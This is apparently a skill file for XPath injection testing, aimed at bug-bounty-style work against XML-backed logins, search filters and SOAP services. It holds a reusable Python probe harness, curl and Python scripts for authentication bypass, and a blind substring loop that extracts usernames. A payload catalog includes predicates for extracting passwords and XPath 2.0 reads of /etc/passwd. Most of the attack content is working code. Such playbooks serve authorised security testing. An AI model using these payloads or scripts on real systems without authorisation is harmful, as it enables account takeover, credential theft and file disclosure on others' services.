---
name: xpath-injection
category: vulnerabilities
aliases: ["xpath", "xpath-injection", "cwe-643"]
description: Executable XPath injection procedure for predicate, expression and node-name positions, with the function and oracle model, per-test curl and python3 probes, boolean bypass, blind substring extraction, namespace handling, the XPath 2.0 escalation gate, decision tree, false positives, evidence bar and platform handoff.
depends_on: [blind-oracle-harness]
---

# XPath Injection

XPath injection targets XML documents and the queries that select nodes from them. It is older
than most bug-bounty programs and still appears in SOAP services, XML-backed login stores,
configuration lookups, and reporting features that never moved to a database. The parser is
small, the escaping is frequently absent, and a single quote is often the whole oracle.

## When this applies

Use this file when any of these are true:

- Login or user lookup reads an XML file such as `users.xml`, `accounts.xml`, or a SAML
  metadata store.
- The application exposes an XML search, filter, or report parameter.
- A SOAP operation takes an XPath expression, a node selector, or a filter string.
- A configuration or feature-flag lookup is driven by an XPath expression.
- A Java, .NET, PHP, or Python service parses XML and evaluates XPath against it.

Do not use it on JSON or SQL backends. The payload shape is similar, but the parser and proof
differ.

## Mechanism: the assumption that breaks

| Mechanism | The assumption that breaks | What you can see | First move |
|---|---|---|---|
| Predicate string concatenation | "The input is data inside a string literal" | A quote changes the parser state: error, type error, result count | Quote probe with a letter control (Test 1) |
| Boolean predicate | "The predicate the developer wrote is the predicate evaluated" | A session or a node set appears for a false credential | `or 1=1` with an `or 1=2` control (Test 2) |
| Result-type conversion | "The response only renders one type" | A node-set, number or boolean renders differently or errors | `count()` versus a node-set expression (Tests 3, 7) |
| Function oracle | "There is no feedback on a failed compare" | `count`, `string-length`, `name` values move the response | Numeric oracle calibration (Test 3) |
| Blind extraction | "A value can only be compared whole" | A per-character predicate is stable | `substring(...,n,1)='a'` loop (Test 4) |
| Attribute predicate | "The role or password is never selectable" | An attribute comparison changes the result | `//user[1]/role='admin'` (Test 5) |
| Node-name position | "The path is fixed code" | An injected name errors or selects a different node | Node-name probe (Test 6) |
| Default namespace | "`//user` names the user nodes" | Empty result although the document has users | `//*[local-name()='user']` (Test 6) |
| XPath 2.0 functions | "XPath cannot touch files or the network" | `doc()`, `collection()`, `unparsed-text()` parse | Engine fingerprint first (Test 8) |
| XSLT `document()` | "XPath injection means file read" | The file read comes from the transformer, not XPath 1.0 | Identify the transformer separately (Test 8) |
| Stored expression | "The first parse is the only parse" | A saved filter is evaluated by a later consumer | Second-order probe (Test 10) |
| Cached response | "The response moved, so the input moved it" | The change survives a cache-bust and fresh session | Cache-bust control (Test 1) |

## Ownership and boundary

This class owns three verdicts: whether a value reaches an XPath expression, which node or
document the expression reads, and the oracle that extracts or bypasses. It owns predicate,
expression and node-name injection.

It does not own, and must not be reported as this class:

- XXE. External entity expansion is a parser configuration bug with its own proof; a DOCTYPE is
  not an XPath payload. The two can coexist on one document, and they are separate findings.
- XSLT injection. Template execution and extension functions are a transformer bug; XPath is the
  selector inside it.
- XPath 2.0 file read or SSRF without engine identification. On a 1.0 engine `doc()` is a syntax
  error, not a finding.
- SQL or JSON parser errors. A quote that reaches a different parser is a lead for that class.
- Code execution. XPath has no eval primitive for code. RCE claims need XSLT extension functions,
  a deserialization sink, or a second vulnerability.

The blind extraction loop is owned with `blind-oracle-harness`; this file decides the oracle and
the payload, that skill decides the cost and the stopping rule.

## Attack Surface

Three contexts:

1. **Predicate injection.** The value lands inside `[...]`. This is the common login and search
   case.
2. **Expression injection.** The whole expression is attacker-controlled, for example a `filter=`
   parameter passed to `XPath.evaluate`.
3. **Node-name injection.** The value becomes a node or attribute name. This is rarer and usually
   error-based.

Inventory these surfaces before payloads:

- XML-backed login and user lookup: `users.xml`, `accounts.xml`, role and permission stores.
- Search, filter and report parameters: `select=`, `filter=`, `query=`, `xpath=`, `where=`,
  `sort=`, `columns=`.
- SOAP operations that accept a node selector or a filter string; SAML metadata lookup.
- Configuration and feature-flag lookups driven by an expression; XML feed renderers and export
  jobs.
- The consumer of a stored expression: saved searches, report templates, scheduled exports.
- The reflection type: whether the endpoint renders a boolean, a string, a node set, or a count.
  That decides which oracle is cheap.

## Parser model: predicates, functions, namespaces, engines

XPath selects nodes with a path and predicates:

```text
/users/user[username='alice' and password='secret']
//user[role='admin']
count(//user)
string-length(//user[1]/username)
substring(//user[1]/username,1,1)
```

The injection lands inside a predicate string literal. A single quote closes the literal; `or`
changes the boolean; functions turn the result into an oracle. XPath 1.0 has no string
concatenation in the SQL sense, but it has enough functions for blind extraction:

| Function | Use |
| --- | --- |
| `count(nodeset)` | Number of nodes; a numeric oracle |
| `string-length(string)` | Length of a value |
| `substring(string, start, len)` | Character-by-character extraction |
| `name(node)` | Node or attribute name |
| `local-name()` | Namespace-independent name |
| `contains(a, b)` | Boolean predicate |
| `starts-with(a, b)` | Prefix oracle |
| `translate(a, from, to)` | Case folding and character mapping |
| `normalize-space()` | Trim and collapse whitespace |

XPath 1.0 has no SQL comments, so a payload must balance the brackets it opens. XPath is
case-sensitive, and a payload that works on one document may not work on another. XPath 2.0 and
3.0 add `doc()`, `collection()`, `unparsed-text()`, and regular expressions. If the engine is
Saxon or BaseX, an injection can become file read or an out-of-band request. XPath 1.0 cannot do
that; do not claim it.

XML namespaces matter. A default namespace can make `//user` return nothing while
`//*[local-name()='user']` works. If the first probe returns empty, test the namespace-agnostic
form before concluding there is no injection.

If the application evaluates an expression from a parameter, test whether the result is reflected
as a string, a node set, or a boolean. The reflection format tells you which oracle to use.

## Discovery Signals

| Signal | Where to find it | Why it matters |
|---|---|---|
| `XPathException`, `Invalid XPath expression`, `The expression must evaluate to a node-set`, `javax.xml.xpath`, `System.Xml.XPath` | Error page, SOAP fault, stack trace | Names the XPath engine and the layer that rejected the input |
| A single quote changes the response while a letter does not | Search field, login field, `filter=` | The quote reaches the expression |
| Generic "invalid credentials" for both users | XML-backed login | The oracle is timing, a second response field, or a session difference |
| Result count, pagination, or "no nodes matched" | Search and report surfaces | A count difference is a cheap boolean oracle |
| SOAP fault with an XPath or XSLT detail | SOAP operation | The operation evaluates an expression server-side |
| `select=`, `filter=`, `query=`, `xpath=` parameters | Query string, JSON body, SOAP header | The expression may be fully attacker-controlled |
| Java stack trace naming Xalan, Saxon or JAXP; .NET naming a navigator | Error output | Engine family decides the 1.0 versus 2.0 gate |

Error oracles decide the next probe. `XPathException` means the expression parser. `The
expression must evaluate to a node-set` means the result type. `Invalid expression` means the
syntax. A Java stack trace names the engine (Xalan, Saxon, JAXP). A .NET `XPathException` names
the navigator.

## Required probe matrix (completion gate)

A parameter is complete only when every probe below has a verdict with evidence for positive and
negative, and each probe has two payload families. One quote is not a tested parameter.

| Probe | Payload family | Control | What a positive proves |
|---|---|---|---|
| `quote` | `alice'`, `alice''` | `alice`, `alicex` | The quote reaches the expression |
| `boolean` | `' or '1'='1` | `' or '1'='2` | The predicate can be made always true |
| `count` | `count(//user)`, `count(//user[1]/@*)` | `count(//nope)` | Numeric evaluation is reachable |
| `length` | `string-length(//user[1]/username)` | same expression on `//user[2]` | Blind extraction is possible |
| `substring` | `substring(//user[1]/username,1,1)='a'` | same with `='z'` | Character-by-character extraction works |
| `name` | `name(//user[1])`, `local-name(//*[1])` | `name(//nope)` | Node and attribute names are visible |
| `namespace` | `//*[local-name()='user']` | `//user` | The document is namespaced, not empty |
| `expression` | `filter=count(//user)` | literal filter `count(//nope)` | The whole expression is attacker-controlled |
| `engine` | `version()`, `system-property('xsl:version')` | XPath 1.0 expression | 2.0+ engine identified before file or network claims |
| `second-order` | stored filter with `' or '1'='1` re-read later | stored plain filter | A later consumer evaluates the stored expression |

## Decision tree

```text
one request with a single quote and a letter control
|-- quote changes status, length or error class, letter does not
|   |-- an error names XPathException, node-set, javax.xml.xpath or System.Xml.XPath
|   |   +-- parser reached: run boolean and count probes (Tests 2, 3)
|   |-- no error, but the result set changed
|   |   +-- predicate injection: boolean channel (Test 2)
|   +-- error text suppressed and nothing moves
|       +-- blind: count/length/substring oracle (Tests 3, 4)
|-- quote and letter both unchanged
|   |-- the value may be bound as an XPath variable, escaped, or the backend is not XPath
|   |-- expression parameter instead of a predicate: test count(//user) (Test 7)
|   |-- stored value evaluated later: second-order (Test 10)
|   +-- matrix exhausted: "not injectable" with a falsifiable control (vendor-026)
|-- empty result for every payload
|   |-- default namespace: retest with //*[local-name()='user'] (Test 6)
|   +-- still empty: the path may be wrong, not injected; record the negative
+-- version() or an engine-specific error identifies a 2.0+ processor
    +-- doc()/unparsed-text()/collection() become candidates (Test 8)
        +-- claim file read or SSRF only with the bytes or the callback
```

## Probe harness

Save this once. Every python block below starts with `exec(open("/tmp/xpath_probe.py").read())`.
Stdlib only.

```bash
cat > /tmp/xpath_probe.py <<'PY'
import hashlib, http.cookiejar, json, os, statistics, time
import urllib.error, urllib.parse, urllib.request

BASE = os.environ.get("OBS_BASE", "https://target.example")
UA = {"User-Agent": "Mozilla/5.0 (compatible; obsidra-xpath/1)", "Accept": "*/*"}

def new_opener():
    """One cookie jar per identity so a cached or pinned session cannot fake a bypass."""
    return urllib.request.build_opener(
        urllib.request.HTTPCookieProcessor(http.cookiejar.CookieJar()))

def send(req, opener=None, timeout=20.0):
    t0 = time.monotonic()
    try:
        with (opener or urllib.request.urlopen)(req, timeout=timeout) as r:
            raw, code = r.read(), r.status
            hdrs = {k.lower(): v for k, v in r.headers.items()}
    except urllib.error.HTTPError as e:
        raw, code = e.read(), e.code
        hdrs = {k.lower(): v for k, v in (e.headers or {}).items()}
    except Exception as e:
        return {"status": 0, "len": 0, "sha": "", "cookie": False, "ms": 0,
                "err": repr(e), "body": ""}
    return {"status": code, "len": len(raw),
            "sha": hashlib.sha256(raw).hexdigest()[:16],
            "cookie": "set-cookie" in hdrs,
            "ms": int((time.monotonic() - t0) * 1000), "err": "",
            "body": raw[:500].decode("utf-8", "replace")}

def call(opener, path, payload=None, field="q", method="GET", password=None,
         extra=None, timeout=20.0):
    url = BASE + path
    headers = dict(UA)
    if method.upper() == "GET":
        if payload is not None:
            url += ("&" if "?" in url else "?") + urllib.parse.urlencode({field: payload})
        req = urllib.request.Request(url, headers=headers, method="GET")
    else:
        form = dict(extra or {})
        if payload is not None:
            form[field] = payload
        if password is not None:
            form["password"] = password
        headers["Content-Type"] = "application/x-www-form-urlencoded"
        req = urllib.request.Request(url, data=urllib.parse.urlencode(form).encode(),
                                     headers=headers, method="POST")
    return send(req, opener, timeout)

def post_json(path, obj, opener=None, timeout=20.0):
    req = urllib.request.Request(BASE + path, data=json.dumps(obj).encode(), method="POST",
                                 headers=dict(UA, **{"Content-Type": "application/json"}))
    return send(req, opener, timeout)

def post_xml(path, xml, action=None, opener=None, timeout=20.0):
    headers = dict(UA, **{"Content-Type": "text/xml; charset=utf-8"})
    if action:
        headers["SOAPAction"] = action
    req = urllib.request.Request(BASE + path, data=xml.encode(), method="POST",
                                 headers=headers)
    return send(req, opener, timeout)

def show(tag, d):
    print("%-38s status=%s len=%s sha=%s cookie=%s ms=%s%s"
          % (tag, d["status"], d["len"], d["sha"], d["cookie"], d["ms"],
             " err=" + d["err"] if d["err"] else ""))

def compare(path, payloads, n=3, **kw):
    for p in payloads:
        rows = [call(None, path, p, **kw) for _ in range(n)]
        kinds = {(d["status"], d["len"], d["sha"]) for d in rows}
        show(repr(p), rows[0])
        print("    samples=%d distinct_classes=%d body=%s"
              % (n, len(kinds), " ".join(rows[0]["body"].split())[:110]))

def pair(path, true_expr, false_expr, n=3, **kw):
    key = lambda d: (d["status"], d["len"], d["sha"])
    ts = {key(call(None, path, true_expr, **kw)) for _ in range(n)}
    fs = {key(call(None, path, false_expr, **kw)) for _ in range(n)}
    print("true  %r classes=%s" % (true_expr, sorted(ts)))
    print("false %r classes=%s" % (false_expr, sorted(fs)))
    print("verdict:", "unstable, retry with one variable" if len(ts) > 1 or len(fs) > 1
          else ("boolean channel" if ts != fs else "no channel"))

def timed(path, payload, n=10, **kw):
    rows = [call(None, path, payload, **kw)["ms"] for _ in range(n)]
    return int(statistics.median(rows)), rows

def note(path, line):
    with open(path, "a") as fh:
        fh.write(line.rstrip() + "\n")
PY
```

## Test 1: Baseline, quote reachability and cache control

Fingerprint the response class first: status, length, hash, error text, and whether the endpoint
sets a cookie. Then send the quote and a letter at the same position.

```bash
T=https://target.example
for q in alice "alice'" "alicex" "alice''"; do
  printf 'q=%-10s ' "$q"
  curl -sS -o /tmp/x1.out -D /tmp/x1.h -w 'status=%{http_code} len=%{size_download} ' -G \
    --data-urlencode "q=$q" "$T/search"
  grep -ioE 'xpathexception|invalid xpath|node-set|javax\.xml\.xpath|system\.xml\.xpath|xalan|saxon|basex|no results' \
    /tmp/x1.out | sort -u | tr '\n' ','
  echo
done
# cache-bust and fresh session: the same quote with a random marker in an unrelated parameter
for q in alice "alice'"; do
  printf 'cache_bust q=%-10s ' "$q"
  curl -sS -o /tmp/x1b.out -w 'status=%{http_code} len=%{size_download}\n' -G \
    --data-urlencode "q=$q" --data-urlencode "cb=$(date +%s%N)" "$T/search"
done
```

```python
python3 - <<'PY'
exec(open("/tmp/xpath_probe.py").read())
for p in ["alice", "alicex", "alice'", "alice''", "'"]:
    show(p, call(None, "/search", p))
for p in ["alice", "alice'"]:
    show("cache-bust " + p, call(None, "/search", p, extra=None))
# a fresh opener and a marker parameter rule out a cached page
show("fresh alice'", call(new_opener(), "/search", "alice'"))
PY
```

A quote that changes the response while a same-length letter does not is the signal. A quote that
only trips a WAF rule proves the WAF, not the parser. If both branches are identical, the value is
bound, escaped, or the backend is not XPath; do not file this class.

## Test 2: Boolean predicate and authentication bypass

Pair requests that differ only in predicate truth, then check which identity the session becomes.
A generic login failure for both a valid and an invalid user means the oracle is a second field or
a timing difference, not the error text.

```bash
T=https://target.example
for u in "' or '1'='1" "' or '1'='2" "' or 1=1 or ''='" "admin' or '1'='1' or 'x'='x" \
         "' or 'x'='x" "' or 'x'='y"; do
  rm -f /tmp/x2.jar
  printf 'user=%-30s ' "$u"
  curl -sS -c /tmp/x2.jar -b /tmp/x2.jar -o /tmp/x2.out -D /tmp/x2.h \
    -w 'login=%{http_code} len=%{size_download} ' \
    --data-urlencode "username=$u" --data-urlencode 'password=wrong-password-on-purpose' \
    "$T/login"
  curl -sS -c /tmp/x2.jar -b /tmp/x2.jar -o /tmp/x2.me \
    -w 'account=%{http_code} len=%{size_download}\n' "$T/account"
  grep -ioE '"(uid|username|role|email)"[^,}]*' /tmp/x2.me | head -3 | tr '\n' ' '
  echo
done
```

```python
python3 - <<'PY'
exec(open("/tmp/xpath_probe.py").read())
for p in ["' or '1'='1", "' or '1'='2", "' or 1=1 or ''='",
          "admin' or '1'='1' or 'x'='x", "' or 'x'='x", "' or 'x'='y"]:
    op = new_opener()
    d = call(op, "/login", p, field="username", method="POST",
             password="wrong-password-on-purpose")
    a = call(op, "/account", None, method="GET")
    show(p, d)
    print("    session_body:", " ".join(a["body"].split())[:150] or "(empty)",
          "account_len=%s" % a["len"])
pair("/search", "alice' or '1'='1", "alice' or '1'='2", n=3)
PY
```

For login bypass, test with a known test account first and a victim account second. A bypass that
logs in as the first node in the XML file is not proof of admin access; inspect the resulting
session and the role it carries. A 302 with a small body can still carry data, so read the body
and the account endpoint.

## Test 3: Node count, length and the numeric oracle

Count and length turn a boolean predicate into numbers. Calibrate them against a control
expression that cannot exist before trusting a difference.

```bash
T=https://target.example
for f in 'count(//user)' 'count(//nope)' 'count(//user[1]/@*)' \
         'string-length(//user[1]/username)' 'string-length(//user[2]/username)' \
         'name(//user[1])' 'name(//nope)' 'local-name(//*[1])'; do
  printf 'filter=%-40s ' "$f"
  curl -sS -o /tmp/x3.out -D /tmp/x3.h -w 'status=%{http_code} len=%{size_download} ' -G \
    --data-urlencode "filter=$f" "$T/report"
  head -c 120 /tmp/x3.out | tr '\n' ' '
  echo
done
```

```python
python3 - <<'PY'
exec(open("/tmp/xpath_probe.py").read())
exprs = ["count(//user)", "count(//nope)", "count(//user[1]/@*)",
         "string-length(//user[1]/username)", "string-length(//user[2]/username)",
         "name(//user[1])", "name(//nope)", "local-name(//*[1])"]
for e in exprs:
    show(e, call(None, "/report", e, field="filter"))
pair("/report", "count(//user)>0", "count(//nope)>0", field="filter", n=3)
pair("/report", "string-length(//user[1]/username)>0",
     "string-length(//nope)>0", field="filter", n=3)
PY
```

Read the reflection format here: a rendered number means the response converted the node set; a
node-set expression that returns markup means the endpoint serializes nodes; a boolean that
renders as `true` or `false` means you have a direct channel. Record which one it is before Test
4, because it decides the extraction cost.

## Test 4: Blind substring extraction

Once the boolean channel is stable, extract one identifier and stop. Use `string-length` to bound
the loop, `contains()` for a fast prefix test, and `substring(...,n,1)='c'` per character on
XPath 1.0. On XPath 2.0 use `string-to-codepoints`/`codepoints-to-string` for a binary search on
the code point; on 1.0 the candidate alphabet costs up to 95 requests per character.

```bash
T=https://target.example
for f in "substring(//user[1]/username,1,1)='a'" \
         "substring(//user[1]/username,1,1)='z'" \
         "contains(//user[1]/username,'al')" \
         "starts-with(//user[1]/username,'al')"; do
  printf 'filter=%-52s ' "$f"
  curl -sS -o /tmp/x4.out -w 'status=%{http_code} len=%{size_download}\n' -G \
    --data-urlencode "filter=$f" "$T/report"
done
```

```python
python3 - <<'PY'
exec(open("/tmp/xpath_probe.py").read())
# calibrate the boolean class with a true and a false predicate
a = call(None, "/report", "count(//user)>0", field="filter")
b = call(None, "/report", "count(//nope)>0", field="filter")
TRUE = (a["status"], a["len"], a["sha"])
print("true class:", TRUE, "false class:", (b["status"], b["len"], b["sha"]))
def holds(expr):
    d = call(None, "/report", expr, field="filter")
    return (d["status"], d["len"], d["sha"]) == TRUE
# bound the value with string-length
lo, hi = 1, 48
while lo < hi:
    mid = (lo + hi) // 2
    if holds("string-length(//user[1]/username)<=%d" % mid):
        hi = mid
    else:
        lo = mid + 1
length = lo
print("length:", length)
# XPath 1.0 character loop; prefix fast test with contains() first
alphabet = "abcdefghijklmnopqrstuvwxyz0123456789._-@"
def char_at(pos):
    for c in alphabet:
        if holds("substring(//user[1]/username,%d,1)='%s'" % (pos, c)):
            return c
    return "?"
value = "".join(char_at(i) for i in range(1, min(length, 24) + 1))
print("recovered:", value)
print("confirm:", holds("//user[1]/username='%s'" % value))
note("/tmp/xpath_log.tsv", "blind_extract\tusername\t%s" % value)
PY
```

Stop at the first field; do not dump the document. Confirm the reconstructed value with one full
equality expression, because a truncated prefix past the end of the string also compares false
and looks like a wrong guess.

## Test 5: Attribute predicates and node-name disclosure

A readable node name and a selectable attribute move the finding from "auth behaves oddly" to
"XML data is selectable". Use `contains`, `starts-with`, `translate` and `normalize-space` to test
predicates that a naive filter would miss.

```bash
T=https://target.example
for f in "name(//user[1])" "local-name(//user[1]/@*)" \
         "//user[1]/role='admin'" "contains(//user[1]/role,'admin')" \
         "starts-with(//user[1]/username,'al')" \
         "translate(//user[1]/username,'ABC','abc')='alice'" \
         "normalize-space(//user[1]/username)='alice'" \
         "//user[1]/@password" "count(//user[password])"; do
  printf 'filter=%-56s ' "$f"
  curl -sS -o /tmp/x5.out -w 'status=%{http_code} len=%{size_download}\n' -G \
    --data-urlencode "filter=$f" "$T/report"
done
```

```python
python3 - <<'PY'
exec(open("/tmp/xpath_probe.py").read())
for e in ["name(//user[1])", "name(//user[1]/@role)", "local-name(//user[1]/@*)",
          "//user[1]/role='admin'", "contains(//user[1]/role,'admin')",
          "starts-with(//user[1]/username,'al')",
          "translate(//user[1]/username,'ABC','abc')='alice'",
          "normalize-space(//user[1]/username)='alice'",
          "//user[1]/@password", "count(//user[password])"]:
    show(e, call(None, "/report", e, field="filter"))
pair("/report", "//user[1]/role='admin'", "//user[1]/role='nobody'",
     field="filter", n=3)
PY
```

`name()` and `local-name()` are the cheapest disclosure of the document shape. `translate()` is
the case-folding bypass when a filter blocks mixed case, and `normalize-space()` defeats a
payload that is rejected for whitespace. The role predicate is the one that turns injection into
privilege when the same expression gates authorization.

## Test 6: Namespaces and node-name injection

A default namespace makes `//user` return nothing while the document has users. Test the
namespace-agnostic form before concluding the parameter is clean. Node-name injection is rarer:
the value becomes a node or attribute name, and the evidence is usually an error or a different
node.

```bash
T=https://target.example
for f in '//user' "//*[local-name()='user']" "//*[namespace-uri()='urn:example'][1]" ; do
  printf 'filter=%-40s ' "$f"
  curl -sS -o /tmp/x6.out -w 'status=%{http_code} len=%{size_download}\n' -G \
    --data-urlencode "filter=$f" "$T/report"
done
# node-name position: the value is used as a node or attribute name
for n in 'username' 'username or 1=1' 'username]|//*[1' '@role'; do
  printf 'field=%-24s ' "$n"
  curl -sS -o /tmp/x6b.out -w 'status=%{http_code} len=%{size_download}\n' -G \
    --data-urlencode "field=$n" "$T/users/sort"
done
```

```python
python3 - <<'PY'
exec(open("/tmp/xpath_probe.py").read())
for e in ["//user", "//*[local-name()='user']", "//*[namespace-uri()='urn:example'][1]"]:
    show(e, call(None, "/report", e, field="filter"))
for n in ["username", "username or 1=1", "username]|//*[1", "@role"]:
    show("node-name " + n, call(None, "/users/sort", n, field="field"))
PY
```

A namespaced document needs `local-name()`. A node-name payload usually produces a syntax error
instead of data; treat the error as reachability and look for the reflected node name before
claiming injection.

## Test 7: Expression injection and the result-type fingerprint

When the whole expression is the parameter, `count()` is the cheapest proof that the endpoint
evaluates rather than echoes. Then map the result type: number, string, node set, boolean.

```bash
T=https://target.example
for f in 'count(//user)' 'count(//nope)' '//user[1]/username' 'true()' 'false()' \
         'name(//user[1])'; do
  printf 'filter=%-32s ' "$f"
  curl -sS -o /tmp/x7.out -D /tmp/x7.h -w 'status=%{http_code} len=%{size_download} ' -G \
    --data-urlencode "filter=$f" "$T/report"
  head -c 100 /tmp/x7.out | tr '\n' ' '
  echo
done
# JSON body and SOAP body keep the same expression in a different transport
curl -sS -o /tmp/x7j.out -w 'json status=%{http_code} len=%{size_download}\n' \
  -H 'Content-Type: application/json' \
  --data '{"filter":"count(//user)","format":"json"}' "$T/api/report"
curl -sS -o /tmp/x7s.out -w 'soap status=%{http_code} len=%{size_download}\n' \
  -H 'Content-Type: text/xml; charset=utf-8' -H 'SOAPAction: "GetUsers"' \
  --data '<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/"><soap:Body><GetUsers><filter>count(//user)</filter></GetUsers></soap:Body></soap:Envelope>' \
  "$T/ws/users"
```

```python
python3 - <<'PY'
exec(open("/tmp/xpath_probe.py").read())
for e in ["count(//user)", "count(//nope)", "//user[1]/username", "true()", "false()",
          "name(//user[1])"]:
    show(e, call(None, "/report", e, field="filter"))
show("json count", post_json("/api/report", {"filter": "count(//user)", "format": "json"}))
show("soap count", post_xml("/ws/users",
    '<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/">'
    '<soap:Body><GetUsers><filter>count(//user)</filter></GetUsers></soap:Body>'
    '</soap:Envelope>', action='"GetUsers"'))
PY
```

Expression injection is a query interface: a reflected number proves evaluation, and only a
selected node or a second-field oracle proves the document behind it. A 200 with the expression
echoed back is reflection, not evaluation.

## Test 8: XPath 2.0 engine gate for file read and SSRF

Do not send `doc()` or `unparsed-text()` until the engine is identified as a 2.0+ processor. Send
`version()` and one engine-specific function; on XPath 1.0 both are syntax errors, which is the
negative that closes the escalation.

```bash
T=https://target.example
for f in 'version()' "system-property('xsl:version')" "doc('file:///etc/passwd')" \
         "unparsed-text('file:///etc/passwd')" "collection('/')"; do
  printf 'filter=%-44s ' "$f"
  curl -sS -o /tmp/x8.out -D /tmp/x8.h -w 'status=%{http_code} len=%{size_download} ' -G \
    --data-urlencode "filter=$f" "$T/report"
  grep -ioE 'saxon|basex|exist|marklogic|xpath 2\.0|xpath 3\.0|invalid expression|syntax error|root:x:0' \
    /tmp/x8.out | sort -u | tr '\n' ','
  echo
done
```

```python
python3 - <<'PY'
exec(open("/tmp/xpath_probe.py").read())
for e in ["version()", "system-property('xsl:version')", "doc('file:///etc/passwd')",
          "unparsed-text('file:///etc/passwd')", "collection('/')"]:
    show(e, call(None, "/report", e, field="filter"))
PY
```

Gate rules:

- `version()` returning a value, a Saxon or BaseX banner, or an engine-specific error is
  identification. The stack name alone is not; a middleware banner can name a product that is not
  the evaluator.
- `doc('file:///etc/passwd')` returning content is file read. A syntax error is not a finding, and
  a 200 with the expression echoed is reflection.
- `unparsed-text('http://...')` is the SSRF primitive. Mint the callback through the platform
  (below), embed the URL, and claim only the callback that arrives.
- `document()` in XSLT is a transformer function, not XPath 1.0. File read and SSRF through it
  belong to the XSLT class; identify the transformer separately before claiming.

## Test 9: Encoding, WAF and well-formed transports

A quote blocked in a query string may pass as an XML entity or inside a JSON or SOAP body, as
long as the document stays well-formed. Client-side validation is not validation; send the
request through the proxy instead of the page.

```bash
T=https://target.example
for q in "alice'" 'alice%27' 'alice&#39;' 'alice&#x27;' 'alice&apos;' \
         "//*[local-name()='user']" "alice' OR '1'='1"; do
  printf 'q=%-32s ' "$q"
  curl -sS -o /tmp/x9.out -w 'status=%{http_code} len=%{size_download}\n' -G \
    --data-urlencode "q=$q" "$T/search"
done
# JSON transport and SOAP transport, same payload
curl -sS -o /tmp/x9j.out -w 'json status=%{http_code} len=%{size_download}\n' \
  -H 'Content-Type: application/json' \
  --data '{"filter":"count(//user)>0","select":"username"}' "$T/api/search"
curl -sS -o /tmp/x9s.out -w 'soap status=%{http_code} len=%{size_download}\n' \
  -H 'Content-Type: text/xml; charset=utf-8' \
  --data '<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/"><soap:Body><Search><expr>//*[local-name()=&quot;user&quot;]</expr></Search></soap:Body></soap:Envelope>' \
  "$T/ws/search"
```

```python
python3 - <<'PY'
exec(open("/tmp/xpath_probe.py").read())
for q in ["alice'", "alice%27", "alice&#39;", "alice&#x27;", "alice&apos;",
          "//*[local-name()='user']", "alice' OR '1'='1"]:
    show(q, call(None, "/search", q))
show("json", post_json("/api/search", {"filter": "count(//user)>0", "select": "username"}))
show("soap", post_xml("/ws/search",
    '<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/">'
    '<soap:Body><Search><expr>//*[local-name()=&quot;user&quot;]</expr></Search>'
    '</soap:Body></soap:Envelope>'))
PY
```

Encoded and parser variants: URL encoding `%27`, `%20`, `%2f`; XML entity encoding `&apos;`,
`&#39;`, `&#x27;`; namespace-agnostic nodes `//*[local-name()='user']`; case and whitespace
(`OR`, tabs, line breaks); and XPath 2.0 functions only after Test 8. A payload that breaks XML
well-formedness fails before the expression is parsed, which is a parser error, not a negative.

## Test 10: Second-order and other XML consumers

A filter saved by one request and evaluated by another is a second parse site. SAML metadata,
SOAP bodies, report templates and XML feeds are separate consumers of the same data, and the
weaker consumer is the entry point (`synack-020`).

```bash
T=https://target.example
# store a filter, then read the surface that re-evaluates it
curl -sS -o /tmp/x10a.out -w 'save status=%{http_code} len=%{size_download}\n' \
  -H 'Content-Type: application/json' \
  --data '{"name":"obsidra-canary","filter":"//user[1]/username=\"alice\""}' "$T/api/reports"
curl -sS -o /tmp/x10b.out -w 'list status=%{http_code} len=%{size_download}\n' "$T/api/reports"
curl -sS -o /tmp/x10c.out -w 'render status=%{http_code} len=%{size_download}\n' \
  "$T/api/reports/1/render?format=xml"
# XML feed consumed by a report template
curl -sS -o /tmp/x10d.out -w 'feed status=%{http_code} len=%{size_download}\n' \
  --data-urlencode 'template=users' --data-urlencode 'xpath=//user' "$T/reports/xml"
```

```python
python3 - <<'PY'
exec(open("/tmp/xpath_probe.py").read())
canary = "obsidra-canary' or '1'='1"
show("save", post_json("/api/reports", {"name": "obsidra-canary", "filter": canary}))
for path in ("/api/reports", "/api/reports/1/render?format=xml"):
    show("read " + path, call(None, path, None, method="GET"))
show("feed", call(None, "/reports/xml", "//user", field="xpath", method="POST",
                  extra={"template": "users"}))
PY
```

The claim is that the stored value is evaluated by a later consumer. Show the store request, the
read request, and the node or error that only the stored expression can produce. A canary that is
only reflected is not injection.

## Deployment matrix

| Stack | Engine | Difference |
| --- | --- | --- |
| Java `XPathFactory` | XPath 1.0 | No `doc()`, no regex; errors are often wrapped |
| Java Saxon | XPath 2.0/3.0 | `doc()`, `collection()`, `unparsed-text()` may reach files or network |
| .NET `XPathDocument` / `XPathNavigator` | XPath 1.0 | `Evaluate` returns typed values; error text differs |
| libxml2 | XPath 1.0 | `xmlXPathEvalExpression`; no network functions |
| PHP `DOMXPath` | XPath 1.0 | libxml2 underneath; warnings may leak paths |
| Python `lxml` | XPath 1.0 | `XPathEvalError` text; `document()` disabled by default |
| BaseX / eXist | XPath 2.0/3.0 | File and HTTP functions are the escalation path |
| XSLT `document()` | XPath 1.0 + XSLT | File read and SSRF through the XSLT function, not XPath alone |

If the application evaluates an expression from a parameter, test whether the result is reflected
as a string, a node set, or a boolean. The reflection format tells you which oracle to use.

## Payload catalog

Predicate and boolean families:

```text
'
' or '1'='1
' or '1'='2
' or 1=1 or ''='
' or 'x'='x
' or 'x'='y
' or true()
' or count(//user)>0 or 'x'='x
' or string-length(//user[1]/password)>0 or 'x'='x
' or substring(//user[1]/password,1,1)='a' or 'x'='x
' or contains(//user[1]/role,'admin') or 'x'='x
' or starts-with(//user[1]/username,'a') or 'x'='x
' or translate(//user[1]/username,'ABC','abc')='alice' or 'x'='x
' or //user[1]/role='admin' or 'x'='x
admin' or '1'='1' or 'x'='x
```

Expression families, when the whole expression is the parameter:

```text
count(//user)
count(//nope)
string-length(//user[1]/username)
substring(//user[1]/username,1,1)='a'
name(//user[1])
local-name(//*[1])
//*[local-name()='user']
//user[1]/@password
//user[1]/role='admin'
```

XPath 2.0 families, only after the engine gate in Test 8:

```text
version()
doc('file:///etc/passwd')
unparsed-text('file:///etc/passwd')
collection('/')
string-to-codepoints(//user[1]/username)
```

Do not send the XPath 2.0 file-read or OOB variants unless the engine is identified as Saxon,
BaseX, or another 2.0+ processor. On a 1.0 engine they are syntax errors, not findings.

